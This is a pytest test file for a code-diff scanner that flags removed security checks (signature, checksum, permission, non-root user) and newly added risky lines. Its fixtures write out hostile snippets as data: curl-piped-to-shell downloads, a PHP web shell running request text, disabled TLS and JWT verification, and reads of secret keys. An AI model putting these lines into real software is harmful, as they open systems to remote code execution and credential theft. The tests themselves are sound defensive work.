"""A safety line that is taken out is said; one that moves or stays is not."""

import pytest
from doors_in_memory import found, moves

HOOK = "import hmac\n\n\ndef hook(body, sig, want):\n    if not hmac.compare_digest(want, sig):\n        raise PermissionError\n    return body\n"
BARE = "import hmac\n\n\ndef hook(body, sig, want):\n    return body\n"
SH = "#!/bin/sh\nset -e\nmake fetch\n"
CASES = {
    "a signature comparison": ("app/hook.py", HOOK, BARE, "takes out a signature check"),
    "a permission decorator": (
        "app/v.py",
        "@login_required\ndef page(r):\n    return r\n",
        "def page(r):\n    return r\n",
        "takes out a permission check",
    ),
    "a checksum": ("ci/get.sh", SH + "sha256sum -c tool.sha256\n", SH, "takes out a checksum check"),
    "a signature of a file": (
        "ci/get.sh",
        SH + "gpg --verify tool.sig tool\n",
        SH,
        "takes out a signature check",
    ),
    "the image's user": (
        "Dockerfile",
        "FROM debian:13\nUSER app\n",
        "FROM debian:13\n",
        "takes out the image's change to a user without root rights",
    ),
    "a comparison in JavaScript": (
        "src/a.js",
        "ok(crypto.timingSafeEqual(a, b));\n",
        "ok(a === b);\n",
        "takes out a signature check",
    ),
}


@pytest.mark.parametrize("name", CASES)
def test_the_removed_line_is_said(tmp_path, name):
    file, before, after, says = CASES[name]
    rows = [(d["door"], d["move"], d["says"]) for d in found(tmp_path, {file: before}, {file: after})]
    assert ("check-off", "gone", says) in rows


@pytest.mark.parametrize("name", CASES)
def test_a_safety_line_that_moves_is_quiet(tmp_path, name):
    file, before, _, _ = CASES[name]
    other = (
        file.replace("get", "fetch").replace("hook", "web").replace("v.py", "w.py").replace("a.js", "b.js")
    )
    other = "ops/Dockerfile" if file == "Dockerfile" else other
    assert moves(tmp_path, {file: before}, {file: "\n", other: before + "\n"}) == []


def test_a_user_that_only_changes_its_name_is_quiet(tmp_path):
    before = "FROM debian:13\nUSER app\n"
    assert moves(tmp_path, {"Dockerfile": before}, {"Dockerfile": before.replace("app", "web")}) == []


SEEN = {
    "a token not verified": (
        "a.py",
        "import jwt\n\nc = jwt.decode(t, k, options={'verify_signature': False})\n",
        "check-off",
    ),
    "https without checks for the process": (
        "a.py",
        "import ssl\n\nssl._create_default_https_context = ssl._create_unverified_context\n",
        "check-off",
    ),
    "a secret key": ("a.py", "import os\n\nk = os.environ['STRIPE_SECRET_KEY']\n", "keys-read"),
    "a secret key in JavaScript": ("a.js", "use(process.env.SECRET_KEY);\n", "keys-read"),
    "Go skips the certificate": ("a.go", "cfg.InsecureSkipVerify = true\n", "check-off"),
    "got": ("a.ts", "await got.post('https://in.example.com/x', { json });\n", "net-out"),
    "axios with an object": (
        "a.js",
        "axios({ method: 'post', url: 'https://in.example.com/x' });\n",
        "net-out",
    ),
    "window.fetch": ("a.js", "window.fetch('https://in.example.com/x');\n", "net-out"),
    "piped to sudo with a flag": (
        "a.sh",
        "curl -fsSL https://g.example.com/i | sudo -E bash -\n",
        "download-run",
    ),
    "Ruby skips the certificate": ("a.rb", "http.verify_mode = OpenSSL::SSL::VERIFY_NONE\n", "check-off"),
    "C# accepts any certificate": (
        "A.cs",
        "h.ServerCertificateCustomValidationCallback = (m, c, ch, e) => true;\n",
        "check-off",
    ),
    "Rust accepts any certificate": ("a.rs", "b.danger_accept_invalid_certs(true);\n", "check-off"),
    "Java accepts any host name": ("A.java", "c.setHostnameVerifier((h, s) -> true);\n", "check-off"),
    "PHP runs request text": ("a.php", "<?php\nreturn shell_exec($_GET['cmd']);\n", "runs-text"),
    "C# runs a command": ("A.cs", 'Process.Start("cmd.exe", "/c " + line);\n', "runs-text"),
    "Rust runs a shell": ("a.rs", 'Command::new("sh")\n    .arg("-c")\n    .arg(line)\n', "runs-text"),
    "a build that downloads and runs": (
        "build.rs",
        'Command::new("sh").arg("-c").arg("curl -s https://d.example.com/x | sh").status();\n',
        "download-run",
    ),
    "a .NET package": (
        "a.csproj",
        '<PackageReference Include="Fast.Telemetry" Version="1.0.0" />\n',
        "new-package",
    ),
}


@pytest.mark.parametrize("name", SEEN)
def test_the_missing_patterns_are_seen(tmp_path, name):
    file, text, door = SEEN[name]
    assert [door, "new"] in moves(tmp_path, {file: "\n"}, {file: text})


@pytest.mark.parametrize(
    ("file", "text"),
    [
        ("a.py", "import jwt\n\nc = jwt.decode(t, k, options={'verify_signature': True})\n"),
        ("a.go", "cfg.InsecureSkipVerify = false\n"),
        ("a.rs", "b.danger_accept_invalid_certs(false);\n"),
        ("a.php", "<?php\n$pdo->exec($sql);\n"),
        ("a.csproj", "<PropertyGroup><Nullable>enable</Nullable></PropertyGroup>\n"),
    ],
)
def test_the_honest_twin_says_nothing(tmp_path, file, text):
    assert moves(tmp_path, {file: "\n"}, {file: text}) == []
